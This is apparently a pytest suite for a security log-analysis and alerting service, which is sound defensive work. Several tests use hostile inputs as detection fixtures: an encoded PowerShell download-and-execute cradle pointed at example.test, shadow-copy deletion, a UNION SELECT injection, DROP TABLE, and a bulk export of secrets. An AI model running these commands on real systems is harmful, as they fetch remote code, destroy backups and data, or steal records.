from concurrent.futures import ThreadPoolExecutor
import base64
from datetime import datetime, timezone
import json
import os
import sqlite3
import subprocess
import sys
import threading

import pytest
import app as app_module
from database import store


def ssh_lines(ip, count=5):
    stamp = datetime.now(timezone.utc).strftime("%b %d %H:%M:%S")
    return "\n".join(
        f"{stamp} host sshd[{100 + n}]: Failed password for admin from {ip} port {40000 + n} ssh2"
        for n in range(count)
    )


def apache_line(path, ip="192.0.2.52"):
    stamp = datetime.now(timezone.utc).strftime("%d/%b/%Y:%H:%M:%S +0000")
    return f'{ip} - - [{stamp}] "GET {path} HTTP/1.1" 200 1 "-" "test"'


def submit(client, source, text, name="Example"):
    return client.post("/api/analysis", params={"source": source}, json={"text": text, "name": name})

ENCODED_POWERSHELL = base64.b64encode(
    "IEX (New-Object Net.WebClient).DownloadString('https://example.test/a')".encode("utf-16le")
).decode("ascii")


def test_batch_results_evidence_history_and_safe_delete(client):
    lines = ssh_lines("192.0.2.51")
    first = submit(client, "ssh", lines).json()
    assert first["ingested"] == 5
    alert = next(alert for alert in first["alerts"] if alert["alert_type"] == "brute_force")
    assert {item["raw_log"] for item in alert["evidence"]} == set(lines.splitlines())
    assert {item["event_id"] for item in alert["evidence"]} == {item["id"] for item in first["events"]}
    assert alert["incident_id"]
    assert not first["unmatched_events"]

    second = submit(client, "ssh", lines).json()
    assert second["id"] != first["id"]
    assert second["duplicates"] == 5
    assert second["alerts"] == []
    assert client.get(f"/api/analysis/{first['id']}").json()["alerts"][0]["id"] == alert["id"]
    assert len(client.get("/api/analysis").json()) == 2
    assert client.patch(f"/api/analysis/{first['id']}", json={"name": "Renamed"}).json()["name"] == "Renamed"
    assert client.delete(f"/api/analysis/{first['id']}").status_code == 200
    assert store.get_alert(alert["id"])
    assert store.get_incident(alert["incident_id"])
    assert client.get(f"/api/analysis/{first['id']}").status_code == 404


def test_batch_isolation_and_unmatched_events(client):
    attack = apache_line("/search?q=1%20UNION%20SELECT%20password")
    benign = apache_line("/health", ip="192.0.2.53")
    first = submit(client, "apache", attack).json()
    second = submit(client, "apache", benign).json()
    assert any(item["alert_type"] == "apache_sql_injection" for item in first["alerts"])
    assert second["alerts"] == []
    assert [event["raw_log"] for event in second["unmatched_events"]] == [benign]


def test_concurrent_batches_do_not_mix_events_or_evidence(client):
    payloads = [ssh_lines("192.0.2.61"), ssh_lines("192.0.2.62")]
    with ThreadPoolExecutor(max_workers=2) as pool:
        batches = list(pool.map(lambda text: submit(client, "ssh", text).json(), payloads))
    for batch, payload in zip(batches, payloads):
        assert batch["ingested"] == 5
        assert {event["raw_log"] for event in batch["events"]} == set(payload.splitlines())
        assert batch["alerts"]
        assert all(
            item["raw_log"] in payload.splitlines()
            for alert in batch["alerts"] for item in alert["evidence"]
        )


@pytest.mark.parametrize(("source", "fields", "alert_type"), [
    ("edr", {"sha256": "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f"}, "edr_malware"),
    ("edr", {"command_line": "vssadmin delete shadows /all"}, "edr_ransomware"),
    ("edr", {"process_name": "powershell.exe", "command_line": f"powershell -EncodedCommand {ENCODED_POWERSHELL}"}, "edr_powershell"),
    ("edr", {"process_name": "powershell.exe", "parent_process": "WINWORD.EXE"}, "edr_powershell"),
    ("edr", {"process_name": "anydesk.exe", "authorized": False}, "edr_remote_tool"),
    ("edr", {"operation": "WriteProcessMemory", "target_process": "other.exe"}, "edr_process_injection"),
    ("edr", {"operation": "registry_set", "registry_key": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run"}, "edr_persistence"),
    ("edr", {"operation": "isolate_endpoint", "status": "success"}, "edr_isolation"),
    ("dns", {"action": "query", "query_type": "A", "query_name": "host.malware.test"}, "dns_suspicious_domain"),
    ("dns", {"action": "query", "query_type": "TXT", "query_name": "a" * 50 + ".example.test"}, "dns_tunneling"),
    ("dns", {"action": "query", "query_type": "A", "query_name": "bcdfghjklmnpqrstvwxyzbcdf.example.test"}, "dns_dga"),
    ("postgresql", {"sql": "GRANT SELECT ON secrets TO analyst"}, "database_privilege_change"),
    ("postgresql", {"sql": "COPY secrets TO '/tmp/export.csv'"}, "database_bulk_export"),
    ("postgresql", {"sql": "DROP TABLE users"}, "database_destructive_operation"),
    ("postgresql", {"sql": "SELECT * FROM secrets", "object": "secrets", "sensitive": True, "access_denied": True}, "database_sensitive_access"),
])
def test_synthetic_source_rules_preserve_exact_evidence(client, source, fields, alert_type):
    line = json.dumps({
        "timestamp": "2024-01-02T03:04:05Z", "source_ip": "192.0.2.90",
        "action": "normal", "user": "analyst", "host": "server", "path": "example.test", **fields,
    })
    batch = submit(client, source, line).json()
    alert = next(alert for alert in batch["alerts"] if alert["alert_type"] == alert_type)
    assert alert["evidence"][0]["raw_log"] == line
    assert alert["evidence"][0]["event_id"] == batch["events"][0]["id"]
    assert alert["incident_id"]


def test_structured_volume_and_invalid_records(client):
    lines = [
        json.dumps({"timestamp": "2024-01-02T03:04:05Z", "source_ip": "192.0.2.91",
                    "action": "query", "query_type": "A", "path": f"{number}.example.test"})
        for number in range(25)
    ]
    batch = submit(client, "dns", "\n".join(lines + ['{"timestamp":"bad"}'])).json()
    assert batch["ingested"] == 25
    assert len(batch["errors"]) == 1
    alert = next(item for item in batch["alerts"] if item["alert_type"] == "dns_query_volume")
    assert {item["raw_log"] for item in alert["evidence"]} == set(lines)


@pytest.mark.parametrize(("domain", "alert_type"), [
    ("host.malware.test", "dns_suspicious_domain"),
    ("a" * 50 + ".example.test", "dns_tunneling"),
    ("bcdfghjklmnpqrstvwxyzbcdf.example.test", "dns_dga"),
])
def test_dns_query_heuristics(client, domain, alert_type):
    line = json.dumps({"timestamp": "2024-01-02T03:04:05Z", "source_ip": "192.0.2.96",
                       "action": "query", "query_type": "A", "path": domain})
    batch = submit(client, "dns", line).json()
    alert = next(item for item in batch["alerts"] if item["alert_type"] == alert_type)
    assert alert["evidence"][0]["raw_log"] == line


def test_shared_incident_survives_batch_deletion(client):
    base = {"timestamp": "2024-01-02T03:04:05Z", "source_ip": "192.0.2.92"}
    first = submit(client, "edr", json.dumps({**base, "action": "normal", "sha256": "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f"})).json()
    second = submit(client, "edr", json.dumps({**base, "action": "normal", "command_line": "schtasks /create /tn test"})).json()
    first_alert, second_alert = first["alerts"][0], second["alerts"][0]
    assert first_alert["incident_relation"] == "new"
    assert second_alert["incident_relation"] == "existing"
    assert first_alert["incident_id"] == second_alert["incident_id"]
    assert client.delete(f"/api/analysis/{first['id']}").status_code == 200
    assert client.get(f"/api/analysis/{second['id']}").json()["alerts"][0]["incident_id"] == first_alert["incident_id"]
    assert len(store.get_incident(first_alert["incident_id"])["alerts"]) == 2


def test_old_event_windows_use_event_time_for_cooldown(client):
    base = {"source_ip": "192.0.2.93", "action": "normal", "sha256": "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f"}
    lines = "\n".join(json.dumps({**base, "timestamp": stamp}) for stamp in (
        "2024-01-01T00:00:00Z", "2024-01-01T00:01:00Z", "2024-01-01T00:10:00Z",
    ))
    batch = submit(client, "edr", lines).json()
    assert [alert["event_timestamp"] for alert in batch["alerts"]] == [
        "2024-01-01 00:00:00", "2024-01-01 00:10:00",
    ]


def test_structured_login_status_does_not_trigger_ssh_rules(client):
    lines = [
        json.dumps({"timestamp": "2024-01-02T03:04:05Z", "source_ip": f"192.0.2.{number}",
                    "user": "alice", "action": "normal", "status": "success"})
        for number in range(1, 7)
    ] + [
        json.dumps({"timestamp": "2024-01-02T03:04:05Z", "source_ip": "192.0.2.99",
                    "user": f"user{number}", "action": "normal", "status": "failed"})
        for number in range(6)
    ]
    assert submit(client, "edr", "\n".join(lines)).json()["alerts"] == []


def test_existing_database_is_migrated_without_losing_records(isolated_store):
    with sqlite3.connect(store.DB_PATH) as conn:
        conn.executescript(store._SCHEMA)
        conn.execute("DROP TABLE analysis_alerts")
        conn.execute("DROP TABLE analysis_events")
        conn.execute("DROP TABLE analysis_batches")
        conn.execute(
            "INSERT INTO logs(timestamp,source_ip,event_type,username,status,raw_log) VALUES(?,?,?,?,?,?)",
            ("2024-01-01 00:00:00", "192.0.2.1", "ssh_login", "alice", "success", "old line"),
        )
    assert store.get_stats()["total_logs"] == 1
    with sqlite3.connect(store.DB_PATH) as conn:
        assert conn.execute("SELECT raw_log FROM logs").fetchone()[0] == "old line"
        assert "structured_data_json" in {row[1] for row in conn.execute("PRAGMA table_info(logs)")}
        assert "format" in {row[1] for row in conn.execute("PRAGMA table_info(analysis_lines)")}
        assert "event_timestamp" in {row[1] for row in conn.execute("PRAGMA table_info(alerts)")}
        assert "incident_relation" in {row[1] for row in conn.execute("PRAGMA table_info(analysis_alerts)")}


def test_legacy_alert_schema_gains_affected_host_and_domain_columns(isolated_store):
    with sqlite3.connect(store.DB_PATH) as conn:
        conn.execute("""CREATE TABLE alerts (
            id INTEGER PRIMARY KEY, timestamp TEXT NOT NULL, alert_type TEXT NOT NULL,
            severity TEXT NOT NULL, source_ip TEXT NOT NULL, description TEXT NOT NULL,
            mitre_id TEXT NOT NULL DEFAULT '', mitre_technique TEXT NOT NULL DEFAULT '',
            tactic TEXT NOT NULL DEFAULT '', resolved INTEGER NOT NULL DEFAULT 0,
            evidence_json TEXT NOT NULL DEFAULT '[]', affected_ips_json TEXT NOT NULL DEFAULT '[]',
            affected_users_json TEXT NOT NULL DEFAULT '[]', affected_paths_json TEXT NOT NULL DEFAULT '[]',
            confidence TEXT NOT NULL DEFAULT 'MEDIUM', remediation_json TEXT NOT NULL DEFAULT '[]',
            fingerprint TEXT NOT NULL DEFAULT '')""")
        conn.execute("""INSERT INTO alerts(timestamp,alert_type,severity,source_ip,description)
                        VALUES('2024-01-01 00:00:00','legacy','LOW','192.0.2.1','existing')""")
    assert store.get_stats()["total_alerts"] == 1
    with sqlite3.connect(store.DB_PATH) as conn:
        columns = {row[1] for row in conn.execute("PRAGMA table_info(alerts)")}
        assert {"affected_hosts_json", "affected_domains_json", "event_timestamp"} <= columns
        assert conn.execute("SELECT description FROM alerts").fetchone()[0] == "existing"


def test_existing_batch_provenance_is_backfilled_without_inventing_snapshot(isolated_store):
    with sqlite3.connect(store.DB_PATH) as conn:
        conn.executescript(store._SCHEMA)
        conn.execute("""INSERT INTO analysis_batches
                     (id,source,name,created_at,status,lines_read,ingested,duplicates,ignored,errors_json)
                     VALUES(?,?,?,?,?,?,?,?,?,?)""",
                     ("old-batch", "ssh", "old", "2024-01-01 00:00:00", "completed", 1, 1, 0, 0, "[]"))
        conn.execute("INSERT INTO logs(timestamp,source_ip,event_type,username,status,raw_log) VALUES(?,?,?,?,?,?)",
                     ("2024-01-01 00:00:00", "192.0.2.1", "ssh_login", "alice", "success", "old line"))
        conn.execute("INSERT INTO analysis_events(batch_id,log_id,inserted) VALUES(?,?,?)", ("old-batch", 1, 1))
        conn.execute("INSERT INTO alerts(timestamp,alert_type,severity,source_ip,description) VALUES(?,?,?,?,?)",
                     ("2024-01-01 00:00:00", "old", "HIGH", "192.0.2.1", "old alert"))
        conn.execute("""INSERT INTO incidents(id,title,status,severity,risk_score,risk_factors_json,
                     entities_json,first_seen,last_seen,created_at,updated_at)
                     VALUES(?,?,?,?,?,?,?,?,?,?,?)""",
                     ("INC-OLD", "old", "New", "HIGH", 50, "{}", "{}", "2024-01-01",
                      "2024-01-01", "2024-01-01", "2024-01-01"))
        conn.execute("INSERT INTO incident_alerts VALUES(?,?)", ("INC-OLD", 1))
        conn.execute("INSERT INTO analysis_alerts(batch_id,alert_id) VALUES(?,?)", ("old-batch", 1))
    batch = store.get_analysis_batch("old-batch")
    assert batch["events"][0]["origin_batch_id"] == "old-batch"
    assert batch["events"][0]["raw_log"] == "old line"
    assert batch["alerts"][0]["incident_snapshot"] is None
    assert batch["alerts"][0]["incident_id"] == "INC-OLD"
    with sqlite3.connect(store.DB_PATH) as conn:
        assert "incident_snapshot_json" in {row[1] for row in conn.execute("PRAGMA table_info(analysis_alerts)")}


def test_detection_failure_rolls_back_batch_and_events(client, monkeypatch):
    def fail(**_kwargs):
        raise RuntimeError("detector failure")

    monkeypatch.setattr(app_module, "run_all", fail)
    with pytest.raises(RuntimeError, match="detector failure"):
        submit(client, "ssh", ssh_lines("192.0.2.95"))
    assert store.list_analysis_batches() == []
    assert store.get_logs() == []


def test_cross_batch_threshold_provenance_and_deduplication(client):
    lines = ssh_lines("192.0.2.111").splitlines()
    first = submit(client, "ssh", "\n".join(lines[:3])).json()
    second = submit(client, "ssh", "\n".join(lines[3:])).json()
    assert first["alerts"] == []
    alert = next(item for item in second["alerts"] if item["alert_type"] == "brute_force")
    assert {item["raw_log"] for item in alert["evidence"]} == set(lines)
    assert {item["source_batch_id"] for item in alert["evidence"]} == {first["id"], second["id"]}
    assert len({item["event_id"] for item in alert["evidence"]}) == 5
    duplicate = submit(client, "ssh", "\n".join(lines)).json()
    assert duplicate["duplicates"] == 5
    assert duplicate["alerts"] == []
    assert client.get(f"/api/analysis/{first['id']}").json()["alerts"] == []
    assert client.delete(f"/api/analysis/{first['id']}").status_code == 200
    assert {item["source_batch_id"] for item in client.get(f"/api/analysis/{second['id']}").json()["alerts"][0]["evidence"]} == {first["id"], second["id"]}


def test_out_of_order_submissions_evaluate_later_persisted_window(client):
    def line(stamp, number):
        return f"{stamp} host sshd[{number}]: Failed password for admin from 192.0.2.110 port {number} ssh2"
    later = [line("2024-01-02T03:04:30Z", n) for n in range(2)]
    earlier = [line("2024-01-02T03:04:00Z", n) for n in range(2, 5)]
    first = submit(client, "ssh", "\n".join(later)).json()
    second = submit(client, "ssh", "\n".join(earlier)).json()
    alert = next(item for item in second["alerts"] if item["alert_type"] == "brute_force")
    assert {item["raw_log"] for item in alert["evidence"]} == set(later + earlier)
    assert {item["source_batch_id"] for item in alert["evidence"]} == {first["id"], second["id"]}
    assert alert["event_timestamp"] == "2024-01-02 03:04:30"


@pytest.mark.parametrize("source", ["edr", "dns", "dhcp", "sqlserver", "postgresql"])
def test_reported_classification_alone_never_creates_structured_finding(client, source):
    actions = ["malware", "ransomware", "suspicious_powershell", "unauthorized_remote_tool",
               "process_injection", "persistence", "endpoint_isolation", "suspicious_domain",
               "tunneling", "dga", "unexpected_assignment", "unusual_login", "privilege_change",
               "bulk_export", "suspicious_query", "unauthorized_sensitive_access"]
    lines = [json.dumps({"timestamp": "2024-01-02T03:04:05Z", "source_ip": "192.0.2.112",
                         "action": action}) for action in actions]
    assert submit(client, source, "\n".join(lines)).json()["alerts"] == []


def test_dhcp_assignment_change_and_database_failed_logins(client):
    base = {"timestamp": "2024-01-02T03:04:05Z", "source_ip": "192.0.2.113",
            "action": "normal", "operation": "assign", "mac": "aa:bb:cc:dd:ee:ff", "host": "node"}
    first = submit(client, "dhcp", json.dumps({**base, "assigned_ip": "192.0.2.10"})).json()
    second = submit(client, "dhcp", json.dumps({**base, "assigned_ip": "192.0.2.11"})).json()
    alert = next(item for item in second["alerts"] if item["alert_type"] == "dhcp_unexpected_assignment")
    assert {item["source_batch_id"] for item in alert["evidence"]} == {first["id"], second["id"]}
    lines = [json.dumps({"timestamp": "2024-01-02T03:04:05Z", "source_ip": "192.0.2.114",
                         "action": "normal", "operation": "login", "user": "alice",
                         "status": "failed", "record": n}) for n in range(5)]
    batch = submit(client, "sqlserver", "\n".join(lines)).json()
    assert any(item["alert_type"] == "database_unusual_login" for item in batch["alerts"])


def test_dns_volume_counts_only_complete_queries(client):
    base = {"timestamp": "2024-01-02T03:04:05Z", "source_ip": "192.0.2.115"}
    lines = [json.dumps({**base, "action": "response", "query_type": "A", "query_name": f"{n}.example"})
             for n in range(25)]
    lines += [json.dumps({**base, "action": "query", "query_name": f"missing{n}.example"}) for n in range(25)]
    assert not submit(client, "dns", "\n".join(lines)).json()["alerts"]
    queries = [json.dumps({**base, "action": "query", "query_type": "A", "query_name": f"ok{n}.example",
                           "response_code": "NXDOMAIN"}) for n in range(25)]
    batch = submit(client, "dns", "\n".join(queries)).json()
    alerts = {item["alert_type"]: item for item in batch["alerts"]}
    assert len(alerts["dns_query_volume"]["evidence"]) == 25
    assert len(alerts["dns_nxdomain_burst"]["evidence"]) == 25


def test_incident_snapshot_is_immutable(client):
    first = submit(client, "apache", apache_line("/search?q=1%20UNION%20SELECT%20password")).json()
    alert = first["alerts"][0]
    original = alert["incident_snapshot"]
    assert original["id"] == alert["incident_id"]
    store.update_incident(alert["incident_id"], status="Investigating", severity="LOW",
                          summary="Changed after submission", entities={"ips": ["192.0.2.200"]})
    reopened = client.get(f"/api/analysis/{first['id']}").json()["alerts"][0]
    assert reopened["incident_snapshot"] == original
    assert reopened["incident_status"] == "Investigating"
    assert reopened["incident_severity"] == "LOW"
    env = {**os.environ, "SENTINEL_SQLITE_FILE": store.DB_PATH, "SENTINEL_DATA_FILE": store.JSON_PATH,
           "PYTHONDONTWRITEBYTECODE": "1"}
    reopened_process = subprocess.run(
        [sys.executable, "-c",
         "import json,sys; from database.store import get_analysis_batch; "
         "print(json.dumps(get_analysis_batch(sys.argv[1])))", first["id"]],
        env=env, check=True, capture_output=True, text=True,
    )
    assert json.loads(reopened_process.stdout)["alerts"][0]["incident_snapshot"] == original


def test_all_ingestion_endpoints_return_resolvable_batch_id(client):
    responses = [
        submit(client, "ssh", ssh_lines("192.0.2.120")),
        client.post("/api/ingest/ssh", json={"text": ssh_lines("192.0.2.121")}),
        client.post("/api/ingest/apache", json={"text": apache_line("/health", "192.0.2.122")}),
        client.post("/api/ingest", json={"source_ip": "192.0.2.123", "raw_log": "generic"}),
        client.post("/api/demo/ingest"),
        client.post("/api/simulate", json={"type": "xss"}),
    ]
    assert all(response.is_success for response in responses)
    ids = [response.json()["batch_id"] for response in responses]
    assert len(set(ids)) == len(ids)
    assert all(client.get(f"/api/analysis/{batch_id}").status_code == 200 for batch_id in ids)


def test_concurrent_threshold_submissions_share_context_without_duplicate_alerts(client):
    lines = ssh_lines("192.0.2.124", 6).splitlines()
    with ThreadPoolExecutor(max_workers=2) as pool:
        batches = list(pool.map(lambda text: submit(client, "ssh", text).json(),
                                ["\n".join(lines[:3]), "\n".join(lines[3:])]))
    alerts = [item for batch in batches for item in batch["alerts"] if item["alert_type"] == "brute_force"]
    assert len(alerts) == 1
    assert {item["source_batch_id"] for item in alerts[0]["evidence"]} == {batch["id"] for batch in batches}


def test_analysis_waits_for_shared_ingestion_lock(isolated_store, monkeypatch):
    entered = threading.Event()
    original = store.create_analysis_batch

    def create_batch(*args, **kwargs):
        entered.set()
        return original(*args, **kwargs)

    monkeypatch.setattr(store, "create_analysis_batch", create_batch)
    with ThreadPoolExecutor(max_workers=1) as pool:
        with app_module._ingest_lock:
            future = pool.submit(app_module._process_analysis, ssh_lines("192.0.2.125"), "ssh", "test")
            assert not entered.wait(0.2)
        assert future.result(timeout=10)["ingested"] == 5
    assert entered.is_set()
